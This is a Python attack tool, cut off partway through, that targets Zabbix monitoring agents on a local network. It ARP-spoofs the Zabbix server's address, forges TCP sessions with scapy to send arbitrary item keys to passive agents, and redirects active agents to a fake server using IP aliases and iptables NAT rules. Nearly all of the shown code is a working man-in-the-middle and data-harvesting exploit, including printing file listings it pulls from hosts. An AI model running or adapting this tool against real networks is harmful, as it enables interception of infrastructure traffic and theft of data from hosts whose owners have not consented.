#!/usr/bin/env python3

import argparse
import ipaddress
import json
import os
import random
import shlex
import socket
import socketserver
import struct
import subprocess
import sys
import threading
import time
import zlib
from dataclasses import dataclass
from datetime import datetime
from typing import Any, Dict, List, Optional, Sequence, Tuple

from scapy.all import (
    ARP,
    AsyncSniffer,
    Ether,
    IP,
    Raw,
    TCP,
    conf,
    get_if_addr,
    get_if_hwaddr,
    getmacbyip,
    sendp,
    srp,
)


ZBX_MAGIC = b"ZBXD"
ZBX_PROTOCOL = 0x01
ZBX_COMPRESS = 0x02
ZBX_LARGE = 0x04
ZABBIX_HEADER = b"ZBXD\x01"
MAX_PACKET = 64 * 1024 * 1024

DEFAULT_AGENT_PORT = 10050
DEFAULT_TIMEOUT = 5.0
DEFAULT_ARP_DELAY = 0.35
DEFAULT_ARP_SCAN_TIMEOUT = 2.0
DEFAULT_SERVER_PORT = 10051
DEFAULT_SCAN_DURATION = 30


@dataclass
class ProbeResult:
    ip: str
    mac: str
    port_open: bool = False
    valid_zabbix: bool = False
    response_data: bytes = b""
    declared_length: Optional[int] = None
    complete: bool = False
    error: str = ""
    packets: Optional[List[Any]] = None


# ============================================================
# Result output
# ============================================================


def format_size(value: Any) -> str:
    if value in (None, ""):
        return "0 B"

    try:
        size = int(value)
    except (TypeError, ValueError):
        return str(value)

    units = ("B", "KB", "MB", "GB", "TB")
    current = float(size)

    for unit in units:
        if abs(current) < 1024 or unit == units[-1]:
            if unit == "B":
                return f"{int(current)} {unit}"
            return f"{current:.2f} {unit}"
        current /= 1024

    return str(size)


def print_readable_response(host_name: str, key: str, data: bytes, raw: bool = False) -> str:
    """Return the formatted response as a string"""
    text = data.decode("utf-8", errors="replace")
    cleaned = text.strip("\x00\r\n\t ")

    if raw:
        return f"[+] RESULT {host_name} | {key}\n{cleaned}"

    try:
        parsed = json.loads(cleaned)
    except json.JSONDecodeError:
        return f"[+] RESULT {host_name} | {key}\n    {text}"

    def get_ci(item: Dict[str, Any], *names: str) -> Any:
        lowered = {str(k).lower(): v for k, v in item.items()}
        for name in names:
            if name.lower() in lowered:
                return lowered[name.lower()]
        return None

    output_lines = [f"[+] RESULT {host_name} | {key}"]

    if isinstance(parsed, list) and parsed and all(isinstance(i, dict) for i in parsed):
        output_lines.append(f"    {len(parsed)} entries")
        output_lines.append(f"    {'TYPE':<12} {'SIZE':>10} {'OWNER':<28} PATH")
        output_lines.append("    " + "-" * 110)

        for item in parsed:
            kind = str(get_ci(item, "type", "filetype") or "file")
            size_str = format_size(get_ci(item, "size", "bytes"))
            owner = str(get_ci(item, "user", "owner") or "")
            full_path = get_ci(item, "pathname", "fullpath", "full_path", "path")

            if not full_path:
                dirname = get_ci(item, "dirname", "directory")
                basename = get_ci(item, "basename", "filename", "name") or ""
                if dirname:
                    dirname_text = str(dirname)
                    separator = "" if dirname_text.endswith(("\\", "/")) else ("\\" if "\\" in dirname_text else "/")
                    full_path = dirname_text + separator + str(basename)
                else:
                    full_path = str(basename)

            output_lines.append(f"    {kind:<12} {size_str:>10} {owner:<28} {full_path}")
    else:
        if isinstance(parsed, (dict, list)):
            rendered = json.dumps(parsed, ensure_ascii=False, indent=4)
        else:
            rendered = cleaned
        output_lines.append("    " + rendered)

    return "\n".join(output_lines)


def save_results_to_file(output_file: str, results: List[Dict[str, Any]], format_type: str = "auto") -> None:
    """
    Save results to a file.
    
    Args:
        output_file: Output file path
        results: List of results
        format_type: auto, json, text, csv
    """
    import os

    # Detect the format from the file extension
    if format_type == "auto":
        if output_file.endswith('.json'):
            format_type = "json"
        elif output_file.endswith('.csv'):
            format_type = "csv"
        else:
            format_type = "text"

    # Create the directory if needed
    dir_path = os.path.dirname(os.path.abspath(output_file))
    if dir_path:
        os.makedirs(dir_path, exist_ok=True)

    if format_type == "json":
        with open(output_file, 'w', encoding='utf-8') as f:
            json.dump(results, f, ensure_ascii=False, indent=2)
        print(f"[+] Results saved to {output_file} (JSON)")

    elif format_type == "csv":
        import csv
        with open(output_file, 'w', newline='', encoding='utf-8') as f:
            if results:
                writer = csv.DictWriter(f, fieldnames=results[0].keys())
                writer.writeheader()
                writer.writerows(results)
        print(f"[+] Results saved to {output_file} (CSV)")

    else:  # text
        with open(output_file, 'w', encoding='utf-8') as f:
            f.write("=" * 80 + "\n")
            f.write(f"ZABBIX SCAN RESULTS\n")
            f.write(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("=" * 80 + "\n\n")

            for result in results:
                f.write(f"HOST: {result.get('host', 'Unknown')}\n")
                f.write(f"IP: {result.get('ip', 'Unknown')}\n")
                f.write(f"KEY: {result.get('key', 'Unknown')}\n")
                f.write("-" * 40 + "\n")
                f.write(result.get('data', 'No data') + "\n")
                f.write("=" * 80 + "\n\n")

        print(f"[+] Results saved to {output_file} (TEXT)")


# ============================================================
# Passive agents: L2 Scapy probe
# ============================================================


def build_zabbix_request(command: str) -> bytes:
    command_data = command.encode("utf-8")
    return ZABBIX_HEADER + struct.pack("<Q", len(command_data)) + command_data


def extract_zabbix_data(payload: bytes) -> Tuple[bytes, Optional[int], bool, bool]:
    if not payload.startswith(ZABBIX_HEADER):
        return payload, None, bool(payload), False

    if len(payload) < 13:
        return payload, None, False, True

    declared_length = struct.unpack("<Q", payload[5:13])[0]
    response_data = payload[13: 13 + declared_length]
    return response_data, declared_length, len(response_data) >= declared_length, True


def complete_zabbix_payload(payload: bytes) -> bool:
    if not payload.startswith(ZABBIX_HEADER) or len(payload) < 13:
        return False

    declared_length = struct.unpack("<Q", payload[5:13])[0]
    return len(payload) >= 13 + declared_length


def restore_arp_for_hosts(interface: str, spoofed_ip: str, hosts: List[Tuple[str, str]], debug: bool = False) -> None:
    """
    Bulk ARP table restore for a list of hosts.
    
    Args:
        interface: Network interface
        spoofed_ip: IP address of the Zabbix server
        hosts: List of (IP, MAC) host pairs to restore
        debug: Debug mode
    """
    if not hosts:
        return

    spoofed_mac = getmacbyip(spoofed_ip)
    if not spoofed_mac:
        print(f"[!] Could not resolve MAC for {spoofed_ip}; ARP restore skipped")
        return

    print(f"[*] Restoring ARP table for {len(hosts)} hosts...")
    
    success_count = 0
    for target_ip, target_mac in hosts:
        try:
            packet = Ether(src=spoofed_mac, dst=target_mac) / ARP(
                op=2,  # ARP Reply
                psrc=spoofed_ip,
                hwsrc=spoofed_mac,
                pdst=target_ip,
                hwdst=target_mac,
            )
            sendp(packet, iface=interface, count=2, inter=0.1, verbose=False)
            success_count += 1
            if debug:
                print(f"[*] ARP restored for {target_ip}")
        except Exception as e:
            if debug:
                print(f"[!] ARP restore failed for {target_ip}: {e}")

    # Send a broadcast ARP for extra reliability
    try:
        broadcast_packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
            op=2,
            psrc=spoofed_ip,
            hwsrc=spoofed_mac,
            pdst="255.255.255.255",
            hwdst="ff:ff:ff:ff:ff:ff",
        )
        sendp(broadcast_packet, iface=interface, count=3, inter=0.2, verbose=False)
        print(f"[*] Broadcast ARP Reply sent for {spoofed_ip}")
    except Exception as e:
        if debug:
            print(f"[!] Failed to send broadcast ARP: {e}")

    print(f"[+] ARP table restored for {success_count}/{len(hosts)} hosts")


class ZabbixProbe:
    def __init__(
        self,
        interface: str,
        target_ip: str,
        target_mac: str,
        spoofed_ip: str,
        command: str,
        target_port: int,
        source_port: Optional[int],
        timeout: float,
        arp_delay: float,
        debug: bool,
    ) -> None:
        self.interface = interface
        self.target_ip = target_ip
        self.target_mac = target_mac
        self.spoofed_ip = spoofed_ip
        self.command = command
        self.target_port = target_port
        self.source_port = source_port if source_port is not None else random.randint(49152, 65535)
        self.timeout = timeout
        self.arp_delay = arp_delay
        self.debug = debug
        self.attacker_mac = get_if_hwaddr(interface)
        self.initial_seq = random.randint(1, 0xFFFFFFFF - 1)
        self.request_payload = build_zabbix_request(command)
        self.arp_modified = False

    def ethernet(self) -> Ether:
        return Ether(src=self.attacker_mac, dst=self.target_mac)

    def debug_print(self, *values: Any, **kwargs: Any) -> None:
        if self.debug:
            print(*values, **kwargs)

    def capture_filter(self) -> str:
        return (
            f"tcp and src host {self.target_ip} and dst host {self.spoofed_ip} "
            f"and src port {self.target_port} and dst port {self.source_port}"
        )

    @staticmethod
    def tcp_data(packet: Any) -> bytes:
        if IP not in packet or TCP not in packet:
            return b""

        ip_layer = packet[IP]
        tcp_layer = packet[TCP]
        ip_total_length = int(ip_layer.len if ip_layer.len is not None else len(bytes(ip_layer)))
        ip_header_length = int(ip_layer.ihl if ip_layer.ihl is not None else 5) * 4
        tcp_header_length = int(tcp_layer.dataofs if tcp_layer.dataofs is not None else 5) * 4
        payload_length = max(0, ip_total_length - ip_header_length - tcp_header_length)
        return bytes(tcp_layer.payload)[:payload_length]

    def send_spoof_arp(self) -> None:
        self.debug_print(
            f"[*] Sending ARP Reply: {self.spoofed_ip} is-at "
            f"{self.attacker_mac} -> {self.target_ip}"
        )
        packet = self.ethernet() / ARP(
            op=2,
            psrc=self.spoofed_ip,
            hwsrc=self.attacker_mac,
            pdst=self.target_ip,
            hwdst=self.target_mac,
        )
        sendp(packet, iface=self.interface, count=1, verbose=False)
        self.arp_modified = True

    def restore_arp(self) -> None:
        if not self.arp_modified:
            return

        spoofed_mac = getmacbyip(self.spoofed_ip)
        if not spoofed_mac:
            self.debug_print(f"[!] Could not resolve MAC for {self.spoofed_ip}; ARP restore skipped")
            return

        packet = Ether(src=spoofed_mac, dst=self.target_mac) / ARP(
            op=2,
            psrc=self.spoofed_ip,
            hwsrc=spoofed_mac,
            pdst=self.target_ip,
            hwdst=self.target_mac,
        )
        sendp(packet, iface=self.interface, count=3, inter=0.15, verbose=False)
        self.debug_print(f"[*] ARP restored for {self.target_ip}")

    def send_syn(self) -> Optional[Any]:
        packet = self.ethernet() / IP(src=self.spoofed_ip, dst=self.target_ip) / TCP(
            sport=self.source_port,
            dport=self.target_port,
            flags="S",
            seq=self.initial_seq,
        )
        sniffer = AsyncSniffer(
            iface=self.interface,
            filter=self.capture_filter(),
            count=1,
            timeout=self.timeout,
            store=True,
        )
        sniffer.start()
        time.sleep(0.05)
        sendp(packet, iface=self.interface, count=1, verbose=False)
        sniffer.join()
        packets = list(sniffer.results or [])
        return packets[0] if packets else None

    def send_handshake_ack(self, syn_ack: Any) -> None:
        packet = self.ethernet() / IP(src=self.spoofed_ip, dst=self.target_ip) / TCP(
            sport=self.source_port,
            dport=self.target_port,
            flags="A",
            seq=int(syn_ack[TCP].ack),
            ack=(int(syn_ack[TCP].seq) + 1) & 0xFFFFFFFF,
        )
        sendp(packet, iface=self.interface, count=1, verbose=False)

    def build_request_packet(self, syn_ack: Any) -> Any:
        return self.ethernet() / IP(src=self.spoofed_ip, dst=self.target_ip) / TCP(
            sport=self.source_port,
            dport=self.target_port,
            flags="PA",
            seq=int(syn_ack[TCP].ack),
            ack=(int(syn_ack[TCP].seq) + 1) & 0xFFFFFFFF,
        ) / Raw(load=self.request_payload)

    def ack_response_packet(self, packet: Any) -> None:
        if TCP not in packet:
            return

        tcp = packet[TCP]
        flags = int(tcp.flags)
        seq_inc = len(self.tcp_data(packet))
        if flags & 0x02:
            seq_inc += 1
        if flags & 0x01:
            seq_inc += 1
        if seq_inc == 0:
            return

        ack_packet = self.ethernet() / IP(src=self.spoofed_ip, dst=self.target_ip) / TCP(
            sport=self.source_port,
            dport=self.target_port,
            flags="A",
            seq=int(tcp.ack),
            ack=(int(tcp.seq) + seq_inc) & 0xFFFFFFFF,
        )
        sendp(ack_packet, iface=self.interface, count=1, verbose=False)

    @staticmethod
    def assemble_segments(segments: Dict[int, bytes]) -> bytes:
        if not segments:
            return b""

        ordered = sorted(segments.items())
        first_seq, first_data = ordered[0]
        result = bytearray(first_data)
        next_seq = first_seq + len(first_data)

        for seq, data in ordered[1:]:
            if seq > next_seq:
                break
            overlap = next_seq - seq
            if overlap >= len(data):
                continue
            result.extend(data[overlap:])
            next_seq += len(data[overlap:])

        return bytes(result)

    def assemble_packets(self, packets: Sequence[Any]) -> bytes:
        segments: Dict[int, bytes] = {}
        for packet in packets:
            if TCP not in packet:
                continue
            data = self.tcp_data(packet)
            if not data:
                continue
            seq = int(packet[TCP].seq)
            previous = segments.get(seq)
            if previous is None or len(data) > len(previous):
                segments[seq] = data
        return self.assemble_segments(segments)

    def capture_response(self, request_packet: Any) -> List[Any]:
        segments: Dict[int, bytes] = {}

        def process(packet: Any) -> None:
            data = self.tcp_data(packet)
            if data:
                seq = int(packet[TCP].seq)
                previous = segments.get(seq)
                if previous is None or len(data) > len(previous):
                    segments[seq] = data
            self.ack_response_packet(packet)

        def stop_filter(_packet: Any) -> bool:
            return complete_zabbix_payload(self.assemble_segments(segments))

        sniffer = AsyncSniffer(
            iface=self.interface,
            filter=self.capture_filter(),
            count=200,
            timeout=self.timeout,
            store=True,
            prn=process,
            stop_filter=stop_filter,
        )
        sniffer.start()
        time.sleep(0.05)
        sendp(request_packet, iface=self.interface, count=1, verbose=False)
        sniffer.join()
        return list(sniffer.results or [])

    def send_rst(self, packet: Any) -> None:
        if packet is None or TCP not in packet:
            return

        tcp = packet[TCP]
        flags = int(tcp.flags)
        increment = len(self.tcp_data(packet))
        if flags & 0x02:
            increment += 1
        if flags & 0x01:
            increment += 1

        rst = self.ethernet() / IP(src=self.spoofed_ip, dst=self.target_ip) / TCP(
            sport=self.source_port,
            dport=self.target_port,
            flags="RA",
            seq=int(tcp.ack),
            ack=(int(tcp.seq) + increment) & 0xFFFFFFFF,
        )
        sendp(rst, iface=self.interface, count=1, verbose=False)

    def run(self) -> ProbeResult:
        result = ProbeResult(ip=self.target_ip, mac=self.target_mac, packets=[])
        try:
            self.send_spoof_arp()
            if self.arp_delay:
                time.sleep(self.arp_delay)

            syn_ack = self.send_syn()
            if syn_ack is None or TCP not in syn_ack:
                result.error = "SYN-ACK not received"
                return result

            if int(syn_ack[TCP].flags) & 0x04:
                result.error = "TCP RST"
                return result

            result.port_open = True
            self.send_handshake_ack(syn_ack)

            packets = self.capture_response(self.build_request_packet(syn_ack))
            result.packets = packets
            if not packets:
                result.error = "No response to the item key"
                return result

            payload = self.assemble_packets(packets)
            response_data, declared_length, complete, valid_header = extract_zabbix_data(payload)
            result.valid_zabbix = valid_header
            result.response_data = response_data
            result.declared_length = declared_length
            result.complete = complete
            self.send_rst(packets[-1])

            if not valid_header:
                result.error = "Response without ZBXD header"
            elif not complete:
                result.error = "Incomplete Zabbix response"

            return result
        finally:
            self.restore_arp()


def arp_sweep(interface: str, network: str, timeout: float) -> List[Tuple[str, str]]:
    packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=network)
    answered, _ = srp(packet, iface=interface, timeout=timeout, retry=0, verbose=False)

    hosts: Dict[str, str] = {}
    for _, response in answered:
        hosts[str(response.psrc)] = str(response.hwsrc)

    return sorted(hosts.items(), key=lambda item: ipaddress.ip_address(item[0]))


def run_discovery_passive(args: argparse.Namespace) -> int:
    network = ipaddress.ip_network(args.discover_passive, strict=False)
    local_ip = get_if_addr(args.interface)

    print(f"[*] ARP-sweeping the whole subnet {network}...")
    hosts = arp_sweep(args.interface, str(network), args.arp_scan_timeout)
    print(f"[+] Active L2 hosts found: {len(hosts)}")

    candidates = [
        (ip, mac)
        for ip, mac in hosts
        if ip not in {local_ip, args.spoofed_ip}
    ]

    results = []
    found = 0
    tested_hosts = []

    for index, (ip, mac) in enumerate(candidates, start=1):
        if args.debug:
            print(f"[*] [{index}/{len(candidates)}] Testing {ip} ({mac})...")

        probe = ZabbixProbe(
            interface=args.interface,
            target_ip=ip,
            target_mac=mac,
            spoofed_ip=args.spoofed_ip,
            command=args.command,
            target_port=args.target_port,
            source_port=args.source_port,
            timeout=args.timeout,
            arp_delay=args.arp_delay,
            debug=args.debug,
        )
        result = probe.run()
        
        tested_hosts.append((ip, mac))
        
        if result.valid_zabbix and result.response_data:
            found += 1
            output = print_readable_response(ip, args.command, result.response_data, raw=args.no_table)
            print(output)
            
            results.append({
                'host': ip,
                'ip': ip,
                'mac': mac,
                'key': args.command,
                'data': result.response_data.decode('utf-8', errors='replace')
            })
        elif args.debug:
            print(f"[-] {ip}: {result.error or 'not a Zabbix Agent'}")

    print(f"[+] Passive Zabbix Agents found: {found}")

    # Bulk ARP restore
    if tested_hosts:
        restore_arp_for_hosts(args.interface, args.spoofed_ip, tested_hosts, args.debug)

    if args.output and results:
        save_results_to_file(args.output, results)

    return 0


def run_single_target(args: argparse.Namespace) -> int:
    target_mac = getmacbyip(args.target_ip)
    if target_mac is None:
        raise RuntimeError(f"Could not resolve MAC address for {args.target_ip}")

    probe = ZabbixProbe(
        interface=args.interface,
        target_ip=args.target_ip,
        target_mac=target_mac,
        spoofed_ip=args.spoofed_ip,
        command=args.command,
        target_port=args.target_port,
        source_port=args.source_port,
        timeout=args.timeout,
        arp_delay=args.arp_delay,
        debug=args.debug,
    )
    result = probe.run()

    if not result.response_data:
        print(result.error or "No response from the Zabbix Agent", file=sys.stderr)
        return 1

    output = print_readable_response(args.target_ip, args.command, result.response_data, raw=args.no_table)
    print(output)

    if args.output:
        results = [{
            'host': args.target_ip,
            'ip': args.target_ip,
            'mac': target_mac,
            'key': args.command,
            'data': result.response_data.decode('utf-8', errors='replace')
        }]
        save_results_to_file(args.output, results)

    return 0


# ============================================================
# Active agents
# ============================================================


def _interface_mac(interface: str) -> bytes:
    import fcntl

    with socket.socket(socket.AF_PACKET, socket.SOCK_RAW) as sock:
        sock.bind((interface, 0))
        info = fcntl.ioctl(
            sock.fileno(),
            0x8927,
            struct.pack("256s", interface[:15].encode("utf-8")),
        )
    return info[18:24]


def send_arp_broadcast(interface: str, ip_to_announce: str) -> None:
    if not interface:
        return

    try:
        local_mac = _interface_mac(interface)
        packed_ip = socket.inet_aton(ip_to_announce)
        full_packet = (
            b"\xff\xff\xff\xff\xff\xff"
            + local_mac
            + b"\x08\x06"
            + b"\x00\x01\x08\x00\x06\x04\x00\x02"
            + local_mac
            + packed_ip
            + b"\xff\xff\xff\xff\xff\xff"
            + packed_ip
        )
        with socket.socket(socket.AF_PACKET, socket.SOCK_RAW) as sock:
            sock.bind((interface, 0))
            sock.send(full_packet)
    except OSError:
        pass


def send_unicast_arp_reply(interface: str, target_ip: str, spoofed_ip: str) -> None:
    if not interface:
        return

    try:
        target_mac = getmacbyip(target_ip)
        if not target_mac:
            return

        local_mac = _interface_mac(interface)
        packed_target_mac = bytes.fromhex(target_mac.replace(":", ""))
        packed_spoofed_ip = socket.inet_aton(spoofed_ip)
        packed_target_ip = socket.inet_aton(target_ip)

        full_packet = (
            packed_target_mac
            + local_mac
            + b"\x08\x06"
            + b"\x00\x01\x08\x00\x06\x04\x00\x02"
            + local_mac
            + packed_spoofed_ip
            + packed_target_mac
            + packed_target_ip
        )
        with socket.socket(socket.AF_PACKET, socket.SOCK_RAW) as sock:
            sock.bind((interface, 0))
            sock.send(full_packet)
        print(f"[+] Unicast ARP Reply sent to {target_ip}.")
    except OSError:
        pass


def send_unicast_restore_arp(interface: str, target_ip: str, original_server_ip: str) -> None:
    if not interface:
        return

    try:
        target_mac = getmacbyip(target_ip)
        server_mac = getmacbyip(original_server_ip)
        if not target_mac or not server_mac:
            return

        packed_server_mac = bytes.fromhex(server_mac.replace(":", ""))
        packed_target_mac = bytes.fromhex(target_mac.replace(":", ""))
        packed_server_ip = socket.inet_aton(original_server_ip)
        packed_target_ip = socket.inet_aton(target_ip)

        full_packet = (
            packed_target_mac
            + packed_server_mac
            + b"\x08\x06"
            + b"\x00\x01\x08\x00\x06\x04\x00\x02"
            + packed_server_mac
            + packed_server_ip
            + packed_target_mac
            + packed_target_ip
        )
        with socket.socket(socket.AF_PACKET, socket.SOCK_RAW) as sock:
            sock.bind((interface, 0))
            sock.send(full_packet)
        print(f"[*] ARP restore sent to host {target_ip}.")
    except OSError:
        pass


def send_mass_restore_arp_broadcast(interface: str, original_server_ip: str) -> None:
    if not interface:
        return

    try:
        server_mac = getmacbyip(original_server_ip)
        if not server_mac:
            return

        packed_server_mac = bytes.fromhex(server_mac.replace(":", ""))
        packed_server_ip = socket.inet_aton(original_server_ip)
        full_packet = (
            b"\xff\xff\xff\xff\xff\xff"
            + packed_server_mac
            + b"\x08\x06"
            + b"\x00\x01\x08\x00\x06\x04\x00\x02"
            + packed_server_mac
            + packed_server_ip
            + b"\xff\xff\xff\xff\xff\xff"
            + packed_server_ip
        )
        with socket.socket(socket.AF_PACKET, socket.SOCK_RAW) as sock:
            sock.bind((interface, 0))
            sock.send(full_packet)
        print(f"[*] Bulk network restore done for {original_server_ip}.")
    except OSError:
        pass


class AutoMassRedirect:
    def __init__(self, interface: str, server_ip: str) -> None:
        self.interface = interface
        self.server_ip = server_ip
        self.added = False

    def install(self) -> None:
        print(f"[*] Adding IP {self.server_ip} to {self.interface}...")
        result = subprocess.run(
            ["ip", "addr", "add", f"{self.server_ip}/24", "dev", self.interface],
            capture_output=True,
            text=True,
            check=False,
        )
        if result.returncode == 0:
            self.added = True
        elif "File exists" not in result.stderr:
            raise RuntimeError(result.stderr.strip() or "Failed to add IP alias")

    def remove(self) -> None:
        if not self.added:
            return
        print(f"[*] Removing temporary IP {self.server_ip} from {self.interface}...")
        subprocess.run(
            ["ip", "addr", "del", f"{self.server_ip}/24", "dev", self.interface],
            capture_output=True,
            text=True,
            check=False,
        )
        self.added = False


class RedirectRule:
    def __init__(
        self,
        interface: str,
        agent_ip: str,
        server_ip: str,
        server_port: int,
        local_port: int,
    ) -> None:
        self.interface = interface
        self.agent_ip = agent_ip
        self.server_ip = server_ip
        self.server_port = server_port
        self.local_port = local_port
        self.installed = False

    def _rule(self) -> List[str]:
        return [
            "-i", self.interface,
            "-s", self.agent_ip,
            "-d", self.server_ip,
            "-p", "tcp",
            "--dport", str(self.server_port),
            "-j", "REDIRECT",
            "--to-ports", str(self.local_port),
        ]

    def install(self) -> None:
        cmd = ["iptables", "-w", "-t", "nat", "-I", "PREROUTING", "1"] + self._rule()
        result = subprocess.run(cmd, check=False)
        if result.returncode != 0:
            raise RuntimeError("Failed to install the iptables REDIRECT rule")
        self.installed = True

    def remove(self) -> None:
        if not self.installed:
            return
        cmd = ["iptables", "-w", "-t", "nat", "-D", "PREROUTING"] + self._rule()
        subprocess.run(cmd, check=False)
        self.installed = False


@dataclass
class ActiveAgent:
    ip: str
    active_requests: int = 0
    heartbeats: int = 0
    data_requests: int = 0
    values: int = 0
    last_seen: float = 0.0
    current_itemid: Optional[int] = None


class ActiveAgentState:
    def __init__(
        self,
        shutdown_trigger: threading.Event,
        interface: str,
        spoofed_ip: str,
        target_host: Optional[str] = None,
        item: Optional[str] = None,
        delay: str = "1s",
        raw_output: bool = False,
        output_file: Optional[str] = None,
    ) -> None:
        self.lock = threading.RLock()
        self.print_lock = threading.Lock()
        self.agents: Dict[str, ActiveAgent] = {}
        self.interface = interface
        self.spoofed_ip = spoofed_ip
        self.discovered_hosts: Dict[str, str] = {}
        self.printed_hosts: set[str] = set()
        self.completed_hosts: set[str] = set()
        self.shutdown_trigger = shutdown_trigger
        self.target_host = target_host
        self.item = item
        self.delay = delay
        self.raw_output = raw_output
        self.output_file = output_file
        self.results: List[Dict[str, Any]] = []
        self.is_mass_action = target_host is None and item is not None
        self._timer_remaining = 0

    def _safe_print(self, message: str, newline: bool = True) -> None:
        """Safe print that preserves the timer line"""
        with self.print_lock:
            if newline:
                print()
            print(message)
            if self._timer_remaining > 0:
                sys.stdout.write(f"\r[*] Server shutdown in: {self._timer_remaining} sec... ")
                sys.stdout.flush()

    def get_agent(self, req: Dict[str, Any], client_address: Tuple[str, int]) -> ActiveAgent:
        host = str(req.get("host") or "")
        client_ip = client_address[0]
        with self.lock:
            self.discovered_hosts[host] = client_ip
            agent = self.agents.setdefault(host, ActiveAgent(ip=client_ip))
            agent.ip = client_ip
            agent.last_seen = time.time()

            if host not in self.printed_hosts:
                self.printed_hosts.add(host)
                self._safe_print(f"[+] Active agent: Hostname='{host}' | IP={client_ip}", newline=True)

            return agent

    def active_checks(self, req: Dict[str, Any], agent: ActiveAgent) -> Dict[str, Any]:
        agent.active_requests += 1
        host_name = str(req.get("host") or "")

        should_send_item = self.is_mass_action or (
            self.target_host is not None and host_name == self.target_host
        )
        if not should_send_item or self.item is None:
            return {"response": "success", "data": []}

        if host_name in self.completed_hosts:
            return {"response": "success", "data": []}

        itemid = random.randint(100000, 999999)
        agent.current_itemid = itemid

        if self.target_host:
            self._safe_print(f"[+] Target active agent {host_name} found. Key: {self.item}", newline=True)

        return {
            "response": "success",
            "config_revision": 1,
            "data": [
                {
                    "key": self.item,
                    "itemid": itemid,
                    "delay": self.delay,
                    "lastlogsize": 0,
                    "mtime": 0,
                }
            ],
        }

    def agent_data(self, req: Dict[str, Any], agent: ActiveAgent) -> Dict[str, Any]:
        agent.data_requests += 1
        data = req.get("data", [])
        host_name = str(req.get("host") or "")

        if not isinstance(data, list):
            return {"response": "success", "data": []}

        for value in data:
            if not isinstance(value, dict):
                continue

            current_id = agent.current_itemid
            if current_id is None or str(value.get("itemid")) != str(current_id):
                continue

            with self.lock:
                if host_name in self.completed_hosts:
                    continue
                self.completed_hosts.add(host_name)

            agent.values += 1
            rendered = str(value.get("value", "")).encode("utf-8")
            result_data = str(rendered, 'utf-8', errors='replace')
            
            self.results.append({
                'host': host_name,
                'ip': agent.ip,
                'key': self.item or '',
                'data': result_data
            })

            output = print_readable_response(host_name, self.item or "", rendered, raw=self.raw_output)
            self._safe_print(output, newline=True)

            if not self.is_mass_action:
                send_unicast_restore_arp(self.interface, agent.ip, self.spoofed_ip)
                self.shutdown_trigger.set()

        return {"response": "success", "data": []}


def recv_exact(sock: socket.socket, size: int) -> bytes:
    out = bytearray()
    while len(out) < size:
        chunk = sock.recv(size - len(out))
        if not chunk:
            raise ConnectionError("Connection closed before the full packet was received")
        out.extend(chunk)
    return bytes(out)


def recv_packet_server(sock: socket.socket) -> Dict[str, Any]:
    magic = recv_exact(sock, 4)

    if magic != ZBX_MAGIC:
        sock.settimeout(0.2)
        buf = bytearray(magic)
        while len(buf) < MAX_PACKET:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            buf.extend(chunk)
        return json.loads(buf.decode("utf-8", errors="ignore").strip())

    flags = recv_exact(sock, 1)[0]
    header = recv_exact(sock, 16 if flags & ZBX_LARGE else 8)
    data_len = struct.unpack("<Q", header[:8])[0] if flags & ZBX_LARGE else struct.unpack("<I", header[:4])[0]

    if data_len > MAX_PACKET:
        raise ValueError(f"Zabbix packet too large: {data_len} bytes")

    payload = recv_exact(sock, data_len)
    if flags & ZBX_COMPRESS:
        payload = zlib.decompress(payload)

    parsed = json.loads(payload.decode("utf-8"))
    if not isinstance(parsed, dict):
        raise ValueError("Expected a JSON object")
    return parsed


def send_packet_server(sock: socket.socket, obj: Dict[str, Any]) -> None:
    response = dict(obj)
    if response.get("response") == "success" and "data" not in response:
        response["data"] = []

    payload = json.dumps(response, separators=(",", ":")).encode("utf-8")
    header = ZBX_MAGIC + bytes([ZBX_PROTOCOL]) + struct.pack("<I", len(payload)) + struct.pack("<I", 0)
    sock.sendall(header + payload)


class ActiveHandler(socketserver.BaseRequestHandler):
    def handle(self) -> None:
        state: ActiveAgentState = self.server.state
        self.request.settimeout(5.0)

        try:
            req = recv_packet_server(self.request)
            agent = state.get_agent(req, self.client_address)
            request_type = req.get("request")

            if request_type == "active checks":
                response = state.active_checks(req, agent)
            elif request_type == "active check heartbeat":
                agent.heartbeats += 1
                response = {"response": "success", "data": []}
            elif request_type == "agent data":
                response = state.agent_data(req, agent)
            else:
                response = {"response": "success", "data": []}

            send_packet_server(self.request, response)
        except (ConnectionError, json.JSONDecodeError, OSError, ValueError, zlib.error):
            return


class ActiveServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def run_active_discovery_timer(shutdown_trigger: threading.Event, duration: int, state: Optional[ActiveAgentState] = None) -> None:
    if duration <= 0:
        return

    start_time = time.time()
    last_printed = 0
    
    while time.time() - start_time < duration:
        if shutdown_trigger.is_set():
            return
        remaining = max(0, int(duration - (time.time() - start_time)))
        
        if state:
            state._timer_remaining = remaining
        
        current_time = int(time.time())
        if current_time != last_printed:
            last_printed = current_time
            sys.stdout.write(f"\r[*] Server shutdown in: {remaining} sec... ")
            sys.stdout.flush()
        
        time.sleep(0.1)

    print("\n[*] Server time expired.")
    shutdown_trigger.set()


def run_arp_keep_alive_loop(
    shutdown_trigger: threading.Event,
    interface: str,
    spoofed_ip: str,
) -> None:
    while not shutdown_trigger.is_set():
        send_arp_broadcast(interface, spoofed_ip)
        for _ in range(8):
            if shutdown_trigger.is_set():
                return
            time.sleep(0.5)


def serve_until_stopped(server: ActiveServer, shutdown_trigger: threading.Event) -> None:
    server.timeout = 0.5
    while not shutdown_trigger.is_set():
        server.handle_request()


def print_discovered_hosts(state: ActiveAgentState) -> None:
    print("\n" + "=" * 70)
    print(f"{'#':<4} {'HOSTNAME':<30} {'IP-ADDRESS':<20}")
    print("-" * 70)
    with state.lock:
        for idx, (host, ip) in enumerate(sorted(state.discovered_hosts.items()), start=1):
            print(f"{idx:<4} {host:<30} {ip:<20}")
    print("=" * 70)


def start_timer(shutdown_trigger: threading.Event, duration: int, state: Optional[ActiveAgentState] = None) -> None:
    if duration > 0:
        threading.Thread(
            target=run_active_discovery_timer,
            args=(shutdown_trigger, duration, state),
            daemon=True,
        ).start()


def run_discovery_active(args: argparse.Namespace) -> int:
    print("[*] ACTIVE agent discovery started.")
    redirect_all = AutoMassRedirect(args.interface, args.spoofed_ip) if args.redirect_all else None
    shutdown_trigger = threading.Event()
    state = ActiveAgentState(
        shutdown_trigger,
        args.interface,
